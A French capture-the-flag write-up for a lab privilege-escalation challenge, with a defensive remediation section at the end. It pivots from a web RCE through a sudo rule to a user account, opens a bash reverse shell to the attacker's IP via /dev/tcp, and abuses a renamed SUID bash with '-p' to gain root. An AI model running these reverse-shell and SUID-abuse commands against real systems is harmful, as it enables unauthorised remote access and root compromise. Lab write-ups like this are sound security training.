# H4ck3rz #2

- **Catégorie :** privilege escalation
- **Difficulté :** easy (1000 pts)
- **Cible :** `10.10.0.69` (h4xx0r_pc)
- **Objectif :** récupérer le `root.txt`
- **Pré-requis :** RCE en `www-data` + règle `(titouan) NOPASSWD: ALL` (cf. H4ck3rz #1)
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
RCE www-data (42sh web, obtenu au challenge #1)
  └─> sudo -u titouan (NOPASSWD: ALL)  →  reverse shell stable en titouan
        └─> énumération SUID  →  /home/titouan/42sh (-rwsrwsrwt root root)
              └─> le binaire "42sh" est en fait bash 5.2 renommé, SUID root
                    └─> bash largue l'euid par défaut  →  contournement avec le flag -p
                          └─> ./42sh -p  →  euid=0(root)  →  cat /root/root.txt  🏁
```

---

## Techniques utilisées

- Reverse shell + stabilisation de TTY (`python -c pty`, `stty`)
- Énumération locale (SUID/SGID, cron, processus root, fichiers inscriptibles)
- Identification d'un binaire déguisé (bash renommé en `42sh`)
- Abus de binaire SUID : shell privilégié via bash `-p`
- Élévation de privilèges (titouan → root via euid effectif)

## Outils utilisés

`nc`, `bash`, `find`, `ps`, `id`, `cat`

---

## 1. Point de départ - pivot vers titouan

À la fin du challenge #1, on disposait d'une **RCE en `www-data`** (via le 42sh web) et de la règle sudo `(titouan) NOPASSWD: ALL`. Le champ web étant **non interactif**, on obtient un vrai shell titouan via un **reverse shell**.

Sur la machine d'attaque :

```bash
nc -lvnp 4444
```

Dans le 42sh web (en s'appuyant sur la règle sudo) :

```bash
sudo -u titouan bash -c 'bash -i >& /dev/tcp/10.8.0.237/4444 0>&1'
```

Stabilisation du TTY côté titouan :

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z, puis sur l'attaquant : stty raw -echo; fg  ; puis export TERM=xterm
```

---

## 2. Énumération locale

`sudo -l` en titouan **demande un mot de passe** (inconnu) → cette voie est fermée. On cherche ailleurs, en priorité les binaires SUID :

```bash
find / -perm -4000 -type f 2>/dev/null
```

```
/home/titouan/42sh          <-- SUID custom, non standard !
/usr/bin/mount
/usr/bin/passwd
/usr/bin/su
/usr/bin/sudo
... (le reste = binaires système standards)
```

```bash
ls -la /home/titouan
```

```
-rwsrwsrwt 1 root root 1298416 42sh          <-- SUID + SGID root
-r-------- 1 titouan titouan      30 user.txt
```

**Analyse des permissions `-rwsrwsrwt` :**
- `rws` (owner **root**) → **SUID** : exécuté, le binaire tourne avec l'identité effective de root.
- `rws` (group **root**) → **SGID**.
- `rwt` (other) → inscriptible par tous + sticky bit.

Un **binaire SUID root personnalisé** est toujours le premier suspect. Les autres pistes (cron `/etc/cron.d/php`, processus `root /root/scripts/init.sh`) ne sont pas accessibles en écriture.

> Remarque : le binaire est world-writable, mais **le réécrire effacerait le bit SUID** (protection noyau à l'écriture), et titouan - non propriétaire - ne pourrait pas le remettre. On l'exploite donc **tel quel**.

---

## 3. Identification - "42sh" = bash renommé

```bash
./42sh
```

```
42sh-5.2$ id
uid=1000(titouan) gid=1000(titouan) groups=1000(titouan)
```

**Deux observations clés :**

1. Le prompt **`42sh-5.2$`** trahit un **bash 5.2** simplement renommé (le projet « 42sh » d'Epitech est un shell, mais ici c'est bash sous un autre nom).
2. Lancé normalement, `id` ne montre **pas** `euid=0` → **bash a largué son privilège SUID**. C'est une protection intégrée : par défaut, bash **abandonne l'euid** s'il diffère de l'uid réel (pour éviter précisément les shells SUID).

---

## 4. Exploitation - bash `-p` (privileged mode)

Bash possède une option **`-p`** qui **désactive** ce largage de privilèges : l'euid effectif est **conservé**.

```bash
./42sh -p
```

```
42sh-5.2# id
uid=1000(titouan) gid=1000(titouan) euid=0(root) egid=0(root) groups=0(root),1000(titouan)
```

**`euid=0(root)`** → le shell tourne avec l'identité **effective** de root. Le prompt passe d'ailleurs de `$` à `#` (indicateur root).

**Analyse :** l'accès aux fichiers sous Linux est vérifié sur l'**euid**, pas l'uid réel. Un euid à 0 suffit donc à lire tout fichier root, sans même appeler `setuid(0)`.

---

## 5. Récupération du flag

```bash
cat /root/root.txt
```

```
EPI{********}
```

🏁 **Challenge validé.** Root obtenu.

> Pour un shell root "complet" (uid réel = 0), l'euid étant à 0 un `setuid(0)` réussit : `python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'`. Inutile ici puisque l'euid suffit à lire le flag.

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais poser le bit SUID sur un shell** (`bash`, `sh`, ou toute copie/renommage comme `42sh`) : un interpréteur SUID root est une porte directe vers root (`bash -p`). C'est un anti-pattern absolu.
- **Ne pas rendre un binaire SUID inscriptible** (`-rwsrwsrwt`) : cumulé au SUID root, c'est une double faute - remplacement du binaire et/ou exécution privilégiée.
- **Auditer régulièrement les SUID** : `find / -perm -4000` doit ne contenir que des binaires système légitimes. Tout SUID custom dans un home utilisateur est une alerte.
- **Principe du moindre privilège sur sudo** : la règle `(titouan) NOPASSWD: ALL` héritée du #1 permettait déjà tout le pivot. Un compte de service (www-data) ne doit avoir aucun droit sudo vers un autre utilisateur.
- **Cloisonner les comptes** : la chaîne www-data → titouan → root repose sur des permissions trop larges à chaque étage ; une seule correction aurait cassé la progression.
